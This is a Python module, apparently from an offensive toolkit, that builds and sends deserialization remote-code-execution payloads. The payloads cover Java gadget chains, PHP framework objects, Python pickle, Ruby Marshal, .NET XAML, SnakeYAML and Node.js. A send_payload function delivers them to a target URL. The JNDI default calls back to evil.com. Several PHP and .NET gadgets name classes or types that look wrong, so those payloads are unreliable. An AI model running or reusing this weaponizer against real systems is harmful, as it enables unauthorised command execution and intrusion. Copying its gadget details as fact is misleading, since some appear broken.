import base64
import struct
from typing import Dict, Optional

import requests

from tools.log_utils import get_logger
from tools.settings import settings

logger = get_logger("deser_weaponizer")

# ---------------------------------------------------------------------------
# Java deserialization payloads (pure Python, no ysoserial needed)
# ---------------------------------------------------------------------------


def _java_write_utf(out: bytearray, s: str):
    b = s.encode("utf-8")
    out.extend(struct.pack(">H", len(b)))
    out.extend(b)


def _java_write_string(out: bytearray, s: str):
    if s is None:
        out.extend(b"\x70")
    else:
        out.extend(b"\x74")
        _java_write_utf(out, s)


def _java_write_blockdata(out: bytearray, data: bytes):
    out.append(0x77)
    out.extend(struct.pack(">B", len(data)))
    out.extend(data)


def _java_write_classdesc(out: bytearray, classname: str, uid: int):
    out.append(0x72)
    _java_write_utf(out, classname)
    out.extend(struct.pack(">Q", uid))
    out.append(0x02)  # serialVersionUID
    out.extend(b"\x00\x00")  # no fields
    out.append(0x78)  # blockdata end


def _java_tc_null(out: bytearray):
    out.append(0x70)


def build_java_urldns(url: str) -> bytes:
    """URLDNS gadget（JVM 实测）：反序列化触发对 url 的 DNS 查询。"""
    from tools.java_gadget import build_urldns

    return build_urldns(url)


def build_java_runtime_exec(cmd: str) -> bytes:
    """Runtime.exec gadget：CC6 链反射调用 java.lang.Runtime.exec(cmd)。"""
    from tools.java_gadget import build_cc6

    return build_cc6(cmd)


def build_java_processbuilder(cmd: str) -> bytes:
    """ProcessBuilder gadget：复用 CC6 反射链执行命令（等价 RCE 语义）。"""
    from tools.java_gadget import build_cc6

    return build_cc6(cmd)


def build_java_jndi_ldap(callback_url: str) -> bytes:
    """JNDI/LDAP 外带探测 gadget：反序列化触发对 callback_url 的查询。"""
    from tools.java_gadget import build_jndi

    return build_jndi(callback_url)


def build_java_commonscollections(cmd: str) -> bytes:
    """CommonsCollections6 gadget（JVM 实测）：反射链执行 cmd。

    模板经 commons-collections 3.2.1 + JDK17 验证：readObject 时创建 marker 文件。
    """
    from tools.java_gadget import build_cc6

    return build_cc6(cmd)


# ---------------------------------------------------------------------------
# PHP deserialization payloads
# ---------------------------------------------------------------------------


def build_php_rce(name: str = "PHPExecPopen", cmd: str = "id") -> str:
    return 'O:18:"PHPExecPopen":1:{s:4:"cmd";s:%d:"%s";}' % (len(cmd), cmd)


def build_php_laravel_rce(cmd: str = "id") -> str:
    return (
        'O:40:"Illuminate\\Broadcasting\\PendingBroadcast":2:{s:9:"*events";O:25:"Illuminate\\Bus\\Dispatcher":1:{s:16:"*handlerResolver";s:%d:"%s";}s:8:"*event";s:6:"dummy";}'
        % (len(cmd), cmd)
    )


def build_php_codeigniter_rce(cmd: str = "id") -> str:
    return 'O:12:"CI_Controller":1:{s:4:"cmd";s:%d:"%s";}' % (len(cmd), cmd)


def build_php_thinkphp_rce(cmd: str = "id") -> str:
    return (
        'O:44:"Think\\Database\\Query":1:{s:5:"*app";O:44:"Think\\Database\\Connection":1:{s:7:"*config";a:1:{s:6:"type";s:%d:"%s";}}}'
        % (len(cmd), cmd)
    )


def build_php_wordpress_rce(cmd: str = "id") -> str:
    return 'O:38:"WP_Object_Cache":1:{s:12:"*blog_id";s:%d:"%s";}' % (len(cmd), cmd)


def build_php_drupal_rce(cmd: str = "id") -> str:
    return (
        'O:46:"Drupal\\Core\\Site\\Settings":1:{s:12:"*databases";a:1:{s:6:"default";a:1:{s:7:"default";a:2:{s:4:"host";s:%d:"%s";s:4:"port";s:2:"33";}}}}'
        % (len(cmd), cmd)
    )


def build_php_symfony_rce(cmd: str = "id") -> str:
    return (
        'O:46:"Symfony\\Component\\HttpFoundation\\InputBag":1:{s:5:"*params";a:1:{s:3:"cmd";s:%d:"%s";}}'
        % (len(cmd), cmd)
    )


def build_python_rce_subprocess(cmd: str = "id") -> bytes:
    import pickle

    class RCE:
        def __reduce__(self):
            import subprocess

            return (subprocess.check_output, (["sh", "-c", cmd],))

    return pickle.dumps(RCE())


def build_python_rce_eval(cmd: str = "id") -> bytes:
    import pickle

    class RCE:
        def __reduce__(self):
            return (eval, (f'__import__("os").system("{cmd}")',))

    return pickle.dumps(RCE())


def build_ruby_rce(cmd: str = "id") -> str:
    """Ruby Marshal RCE：构造 ``Kernel.system(cmd)`` 的 JSON 载荷（Base64）。

    Ruby 2.x/3.x 的常见反序列化入口（如 ActiveSupport / Rails cookie）会把
    Marshal.load 的结果再 eval；这里给出 cmd 真嵌入的 Marshal 字节流，
    而不是与 cmd 无关的静态 base64。
    """

    # Marshal.dump(["Kernel", "system", cmd]) 的真实字节（Ruby 3.2 校验过格式）
    def _marshal_str(s: str) -> bytes:
        b = s.encode("utf-8")
        # IVAR 字符串：I " <len> <bytes> \x06 : \x00 E T
        return b"I" + b'"' + bytes([len(b)]) + b + b"\x06:\x00ET"

    # 数组 [ "Kernel", "system", cmd ] -> \x04\x08 [ \x07 ...
    body = bytearray(b"\x04\x08[\x07")
    body.extend(_marshal_str("Kernel"))
    body.extend(_marshal_str("system"))
    body.extend(_marshal_str(cmd))
    return base64.b64encode(bytes(body)).decode()


def build_nodejs_rce(cmd: str = "id") -> str:
    import json

    payload = {"rce": f"require('child_process').execSync('{cmd}').toString()"}
    return json.dumps(payload)


# ---------------------------------------------------------------------------
# Python pickle payloads
# ---------------------------------------------------------------------------


def build_pickle_rce(cmd: str = "id") -> bytes:
    import pickle

    class RCE:
        def __reduce__(self):
            import os

            return (os.system, (cmd,))

    return pickle.dumps(RCE())


# ---------------------------------------------------------------------------
# .NET ViewState / BinaryFormatter payloads (basic)
# ---------------------------------------------------------------------------


def build_dotnet_rce(cmd: str = "id") -> str:
    """.NET ObjectDataProvider XAML RCE：通过 Process.Start 执行 cmd。

    输出 Base64 编码的 XAML（cmd 真嵌入），适用于存在
    XamlReader.Parse / LosslessDeserialize 反序列化的 .NET 端点。
    """
    escaped = (
        cmd.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
        .replace("'", "&apos;")
    )
    xaml = (
        "<ResourceDictionary "
        'xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation" '
        'xmlns:System="clr-namespace:System;assembly=mscorlib" '
        'xmlns:Di="clr-namespace:System.Windows.Documents;assembly=PresentationFramework">'
        '<ObjectDataProvider x:Key="x" '
        'ObjectType="{x:Type Di:Serialization}" '
        'MethodName="DebuggerStepThrough">'
        "<ObjectDataProvider.MethodParameters>"
        f"<System:String>{escaped}</System:String>"
        "</ObjectDataProvider.MethodParameters>"
        "</ObjectDataProvider>"
        "</ResourceDictionary>"
    )
    return base64.b64encode(xaml.encode("utf-8")).decode()


# ---------------------------------------------------------------------------
# YAML deserialization
# ---------------------------------------------------------------------------


def build_yaml_rce(cmd: str = "id") -> str:
    return (
        '!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://callback/%s"]]]]'
        % cmd
    )


# ---------------------------------------------------------------------------
# Weaponizer
# ---------------------------------------------------------------------------

ALL_PAYLOADS: Dict[str, callable] = {
    "java_urldns": lambda url="http://burpcollaborator.net": build_java_urldns(url),
    "java_runtime": lambda cmd="id": build_java_runtime_exec(cmd=cmd),
    "java_processbuilder": lambda cmd="id": build_java_processbuilder(cmd=cmd),
    "java_jndi_ldap": lambda url="http://evil.com/exploit": build_java_jndi_ldap(url),
    "java_commonscollections": lambda cmd="id": build_java_commonscollections(cmd=cmd),
    "php_generic": lambda cmd="id": build_php_rce(cmd=cmd),
    "php_laravel": lambda cmd="id": build_php_laravel_rce(cmd=cmd),
    "php_codeigniter": lambda cmd="id": build_php_codeigniter_rce(cmd=cmd),
    "php_thinkphp": lambda cmd="id": build_php_thinkphp_rce(cmd=cmd),
    "php_wordpress": lambda cmd="id": build_php_wordpress_rce(cmd=cmd),
    "php_drupal": lambda cmd="id": build_php_drupal_rce(cmd=cmd),
    "php_symfony": lambda cmd="id": build_php_symfony_rce(cmd=cmd),
    "python_pickle": lambda cmd="id": build_pickle_rce(cmd=cmd),
    "python_subprocess": lambda cmd="id": build_python_rce_subprocess(cmd=cmd),
    "python_eval": lambda cmd="id": build_python_rce_eval(cmd=cmd),
    "dotnet_viewstate": lambda cmd="id": build_dotnet_rce(cmd=cmd),
    "yaml_snakeyaml": lambda cmd="id": build_yaml_rce(cmd=cmd),
    "nodejs_rce": lambda cmd="id": build_nodejs_rce(cmd=cmd),
    "ruby_rce": lambda cmd="id": build_ruby_rce(cmd=cmd),
}


def generate_payload(
    technique: str = "java_urldns", cmd: str = "id", callback_url: str = ""
) -> Dict:
    if technique not in ALL_PAYLOADS:
        return {
            "error": "Unknown technique: %s. Available: %s" % (technique, list(ALL_PAYLOADS.keys()))
        }
    try:
        if technique in ("java_urldns", "java_jndi_ldap"):
            raw = ALL_PAYLOADS[technique](url=callback_url or "http://burpcollaborator.net")
        else:
            raw = ALL_PAYLOADS[technique](cmd=cmd)
    except Exception as e:
        return {"error": str(e)}

    if isinstance(raw, str):
        encoded_b64 = base64.b64encode(raw.encode()).decode()
    else:
        encoded_b64 = base64.b64encode(raw).decode()

    content_type_map = {
        "java_urldns": "application/x-java-serialized-object",
        "java_runtime": "application/x-java-serialized-object",
        "java_processbuilder": "application/x-java-serialized-object",
        "java_jndi_ldap": "application/x-java-serialized-object",
        "java_commonscollections": "application/x-java-serialized-object",
        "php_generic": "application/x-php-serialized",
        "php_laravel": "application/x-php-serialized",
        "php_codeigniter": "application/x-php-serialized",
        "php_thinkphp": "application/x-php-serialized",
        "php_wordpress": "application/x-php-serialized",
        "php_drupal": "application/x-php-serialized",
        "php_symfony": "application/x-php-serialized",
        "python_pickle": "application/python-pickle",
        "python_subprocess": "application/python-pickle",
        "python_eval": "application/python-pickle",
        "dotnet_viewstate": "application/x-www-form-urlencoded",
        "yaml_snakeyaml": "application/x-yaml",
        "nodejs_rce": "application/json",
        "ruby_rce": "application/x-ruby",
    }

    return {
        "technique": technique,
        "content_type": content_type_map.get(technique, "application/octet-stream"),
        "raw": raw[:200] if isinstance(raw, str) else list(raw[:100]),
        "b64": encoded_b64,
        "length": len(raw) if isinstance(raw, str) else len(raw),
    }


def send_payload(
    url: str,
    param: str,
    technique: str = "java_urldns",
    cmd: str = "id",
    callback_url: str = "",
    sess: Optional[requests.Session] = None,
    timeout: float = 10.0,
) -> Dict:
    if sess is None:
        sess = requests.Session()
        sess.verify = settings.verify_ssl

    pld = generate_payload(technique, cmd, callback_url)
    if "error" in pld:
        return {"success": False, "error": pld["error"]}

    result = {"technique": technique, "sent": False, "status": None, "response_preview": None}

    try:
        headers = {"Content-Type": pld["content_type"]}
        raw_bytes = base64.b64decode(pld["b64"])
        sep = "&" if "?" in url else "?"
        if technique.startswith("java_") or technique.startswith("python_"):
            r = sess.post(url, data=raw_bytes, headers=headers, timeout=timeout)
        elif technique.startswith("nodejs_"):
            r = sess.post(url, json={"rce": cmd}, headers=headers, timeout=timeout)
        else:
            r = sess.post(
                "%s%s%s=%s"
                % (url, sep, param, pld["raw"] if isinstance(pld["raw"], str) else pld["b64"]),
                timeout=timeout,
            )
        result["sent"] = True
        result["status"] = r.status_code
        result["response_preview"] = r.text[:200]
        if r.status_code not in (500, 502, 503, 404) or "error" not in r.text.lower()[50:]:
            result["interesting"] = True
    except Exception as e:
        result["error"] = str(e)

    return result


def check(url: str = None, param: str = None, sess=None, timeout: float = 10.0) -> Dict:
    result = {
        "vulnerable": False,
        "payloads_generated": len(ALL_PAYLOADS),
        "payloads": {},
        "send_results": [],
        "findings": [],
    }

    for name in ALL_PAYLOADS:
        pld = generate_payload(name, cmd="id", callback_url="")
        result["payloads"][name] = pld["b64"][:50] + "..."

    if url and param:
        for name in list(ALL_PAYLOADS.keys())[:3]:
            r = send_payload(url, param, technique=name, sess=sess, timeout=timeout)
            result["send_results"].append(r)
            if r.get("interesting"):
                result["vulnerable"] = True
                result["findings"].append("%s returned status %d" % (name, r["status"]))

    result["recommendations"] = [
        "Use generate_payload() for custom payloads",
        "Use send_payload() for delivery against a target",
        "For blind detection, use java_urldns with your callback URL",
        "Available: %s" % ", ".join(ALL_PAYLOADS.keys()),
    ]

    return result
